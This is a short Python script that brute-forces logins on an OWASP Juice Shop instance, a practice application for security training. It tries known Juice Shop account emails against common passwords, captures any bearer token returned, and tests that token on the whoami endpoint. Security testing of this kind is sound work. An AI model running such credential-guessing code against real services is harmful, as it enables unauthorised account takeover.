import requests

class AuthTester:
    def __init__(self, base_url):
        self.base_url = base_url.rstrip("/")
        self.login_api = self.base_url + "/rest/user/login"
        self.token = None

    def brute_force(self):
        print("[*] Running Juice Shop Authentication Test...")
        usernames = ["admin@juice-sh.op", "jim@juice-sh.op", "bender@juice-sh.op"]
        passwords = ["admin123", "123456", "password"]

        for user in usernames:
            for pwd in passwords:
                data = {"email": user, "password": pwd}
                try:
                    r = requests.post(self.login_api, json=data)
                except:
                    continue

                if r.status_code == 200:
                    token = r.json().get("authentication", {}).get("token")
                    if token:
                        self.token = token
                        print(f"[+] Weak Credentials Found: {user}:{pwd}")
                        return

        print("[-] No weak credentials found.")

    def session_test(self):
        if not self.token:
            print("[-] No token to test session.")
            return

        headers = {"Authorization": f"Bearer {self.token}"}
        r = requests.get(self.base_url + "/rest/user/whoami", headers=headers)

        if r.status_code == 200:
            print("[+] Token valid:", r.json())
        else:
            print("[-] Token invalid.")
